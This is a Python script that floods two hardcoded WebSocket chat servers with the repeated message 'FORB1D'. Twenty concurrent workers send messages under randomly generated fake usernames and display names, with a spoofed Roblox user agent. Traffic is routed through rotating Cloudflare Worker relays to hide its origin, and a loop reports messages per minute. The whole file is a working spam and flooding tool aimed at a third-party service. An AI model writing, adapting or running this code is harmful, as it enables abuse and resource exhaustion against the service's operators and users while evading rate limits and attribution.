import asyncio
import json
import os
import random
import string
import sys
import time
import uuid
from urllib.parse import quote

import aiohttp

# ===== CONFIG =====
MESSAGE     = os.environ.get("NP_MESSAGE", "🟥🟥🟥 FORB1D 🟥🟥🟥")
WORKERS     = int(os.environ.get("NP_WORKERS", "20"))

# Paste 1–5 Cloudflare Worker relay URLs (comma-separated)
RELAYS = [
    r.strip() for r in os.environ.get("NP_RELAYS", "").split(",") if r.strip()
]
# fallback to direct if no relays set
if not RELAYS:
    print("[!] No relays set in NP_RELAYS — using direct connection", flush=True)
    RELAYS = ["DIRECT"]

SERVER_A    = "wss://server1.vpacc1122.workers.dev/ws"
SERVER_B    = "wss://server2-dot.guys30341.workers.dev/ws"
HEADERS     = {"User-Agent": "Roblox/WinInet"}

DISPLAYS = [
    "🟥FORB1D🟥", "🚨FORB1D🚨", "⬛FORB1D⬛", "⚠️FORB1D⚠️",
    "🟨FORB1D🟨", "🔴FORB1D🔴", "FORB1D", "FORB1D!!", "FORBID",
]

_ADJ = ["dark","real","king","xd","itz","pro","ultra","shadow","crimson","frost",
        "neon","cyber","nova","wild","iron","lazy","toxic","silent","happy","dead",
        "cool","epic","mad","big","red","gold","evil","swift","vivid","rapid"]
_NOUN = ["tiger","wolf","ghost","blade","storm","fire","moon","star","night","knight",
         "hunter","sniper","gamer","boss","raptor","ember","byte","void","zero","pixel",
         "reaper","viper","hawk","skull","fox","bear","lion","panda","dragon","phoenix"]

def gen_username():
    s = random.randint(0, 6)
    if s == 0: return f"{random.choice(_ADJ)}{random.choice(_NOUN)}_{random.randint(100,99999)}"
    if s == 1: return f"xX_{random.choice(_ADJ).title()}{random.randint(10,9999)}_Xx"
    if s == 2: return f"{random.choice(_ADJ)}_{random.choice(_NOUN)}{random.randint(1,999)}"
    if s == 3:
        a = ''.join(random.choices(string.ascii_lowercase, k=random.randint(4, 8)))
        return f"{a}{random.randint(10,99999)}"
    if s == 4:
        a = random.choice(_ADJ).replace('a','4').replace('e','3').replace('i','1').replace('o','0')
        return f"{a}_{random.choice(_NOUN)}{random.randint(1,99)}"
    if s == 5: return f"{random.choice(_ADJ).title()}{random.choice(_NOUN).title()}Xx"
    names = ["jake","alex","mike","john","lily","emma","sara","noah","maya","ryan"]
    return f"{random.choice(names)}{random.randint(10,9999)}"

def target_url(username, job_id):
    base = SERVER_A if int(time.time() // 43200) % 2 == 0 else SERVER_B
    return f"{base}?username={quote(username)}&jobId={quote(job_id, safe='')}"

def ws_url(username, job_id):
    """Build final URL — either direct or wrapped in a relay."""
    target = target_url(username, job_id)
    relay  = random.choice(RELAYS)
    if relay == "DIRECT":
        return target
    return f"{relay}/?t={quote(target, safe='')}"


STATS = {"ok": 0, "fail": 0, "t0": time.time()}


async def worker(session, wid):
    while True:
        username = gen_username()
        job_id   = str(uuid.uuid4())
        display  = random.choice(DISPLAYS)
        url      = ws_url(username, job_id)

        try:
            async with session.ws_connect(
                url,
                headers=HEADERS,
                timeout=8,
                autoping=False,
                max_msg_size=1024 * 1024,
            ) as ws:
                payload = json.dumps(
                    {
                        "message": MESSAGE,
                        "type": "send",
                        "jobId": job_id,
                        "recipient": "",
                        "displayName": display,
                    },
                    separators=(",", ":"),
                    ensure_ascii=False,
                )
                await ws.send_str(payload)
                await ws.close()
            STATS["ok"] += 1
            await asyncio.sleep(random.uniform(0.01, 0.04))
        except Exception:
            STATS["fail"] += 1
            await asyncio.sleep(0.6 + random.uniform(0, 0.3))


async def stats_loop():
    while True:
        await asyncio.sleep(3)
        el = time.time() - STATS["t0"]
        rate = STATS["ok"] / el if el > 0 else 0
        print(
            f"[stats] ok={STATS['ok']} fail={STATS['fail']} "
            f"{rate:.1f}/s ({rate*60:.0f}/min) | relays={len(RELAYS)}",
            flush=True,
        )


async def main():
    print(f"[*] message={MESSAGE!r}", flush=True)
    print(f"[*] workers={WORKERS}", flush=True)
    print(f"[*] relays={len(RELAYS)} → {RELAYS[:2]}...", flush=True)

    timeout = aiohttp.ClientTimeout(total=15, connect=8, sock_connect=8, sock_read=8)
    connector = aiohttp.TCPConnector(limit=0, force_close=True)
    async with aiohttp.ClientSession(timeout=timeout, connector=connector, trust_env=False) as session:
        workers = [asyncio.create_task(worker(session, i)) for i in range(WORKERS)]
        stats   = asyncio.create_task(stats_loop())
        try:
            await asyncio.gather(*workers)
        finally:
            stats.cancel()


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\n[*] stopped", flush=True)
        sys.exit(0)
